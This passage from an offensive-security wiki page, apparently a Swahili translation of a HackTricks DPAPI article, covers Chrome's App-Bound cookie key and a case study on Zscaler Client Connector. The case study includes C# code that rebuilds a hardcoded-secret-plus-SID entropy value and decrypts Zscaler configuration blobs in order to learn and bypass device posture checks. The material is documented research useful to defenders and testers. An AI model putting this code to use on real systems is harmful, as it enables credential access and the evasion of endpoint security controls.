* **Usimbaji fiche wa vidakuzi wa Chrome 127 “App-Bound”** (Julai 2024) ulibadilisha ulinzi wa awali uliotegemea DPAPI pekee kwa kuongeza ufunguo unaohifadhiwa katika **Kidhibiti cha Hati za Utambulisho** cha mtumiaji. Usimbuaji wa vidakuzi nje ya mtandao sasa unahitaji masterkey ya DPAPI na **ufunguo wa app-bound uliofungwa kwa GCM**. SharpChrome v2.3 na DonPAPI 2.x zinaweza kurejesha ufunguo huo wa ziada zinapoendeshwa katika muktadha wa mtumiaji.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Uchunguzi kifani: Zscaler Client Connector – Entropi maalum inayotokana na SID

Zscaler Client Connector huhifadhi faili kadhaa za usanidi chini ya `C:\ProgramData\Zscaler` (kwa mfano, `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Kila faili husimbwa kwa njia fiche kwa **DPAPI (wigo wa mashine)** , lakini mtengenezaji hutoa **entropi maalum** ambayo *hukokotolewa wakati wa utekelezaji* badala ya kuhifadhiwa kwenye diski.<sup>[[1]](#references)</sup>

Entropi hujengwa upya kutokana na vipengele viwili:

1. Siri iliyowekwa moja kwa moja ndani ya `ZSACredentialProvider.dll`.
2. **SID** ya akaunti ya Windows ambayo usanidi unahusiana nayo.

Algoriti iliyotekelezwa na DLL ni sawa na:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Kwa kuwa siri imepachikwa kwenye DLL inayoweza kusomwa kutoka kwenye diski, **mshambulizi yeyote wa ndani aliye na haki za SYSTEM anaweza kuunda upya entropy kwa SID yoyote** na kusimbua blob bila kuunganishwa:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Usimbuaji hutoa usanidi kamili wa JSON, ikijumuisha kila **ukaguzi wa hali ya kifaa** na thamani yake inayotarajiwa – taarifa yenye thamani kubwa sana unapojaribu kukwepa ukaguzi unaotekelezwa upande wa mteja.

> DOKEZO: Vipengee vingine vilivyosimbwa (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) vinalindwa kwa DPAPI **bila** entropy (baiti `16` za sifuri). Kwa hiyo, vinaweza kusimbuliwa moja kwa moja kwa kutumia `ProtectedData.Unprotect` mara tu haki za SYSTEM zinapopatikana.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Synacktiv – Je, unapaswa kuamini zero trust yako? Kukwepa ukaguzi wa hali ya Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Siri za DPAPI. Uchambuzi wa usalama na urejeshaji wa data katika DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Kusoma Siri Zilizosimbwa kwa DPAPI kwa kutumia Mimikatz na C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI (Kiolesura cha Programu cha Ulinzi wa Data) Athari ya Usalama ya Udanganyifu](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Kuimarisha usalama wa vidakuzi vya Chrome kwenye Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: Utoaji Rahisi wa Entropy ya Hiari ya DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Maelezo ya toleo la hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – Hifadhi ya GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – Ukurasa wa mradi wa PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: Matumizi mabaya ya AD ACL, kuvunja Argon2 ya KeePassXC, na usimbuaji wa DPAPI hadi kuwa msimamizi wa DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Matumizi na chaguo](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI yakitumiwa: matumizi ya AI katika mashambulizi halisi dhidi ya mashirika](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Kuhifadhi Data Iliyosimbwa ya Seva ya Ripoti](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - Faili ya usanidi ya RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
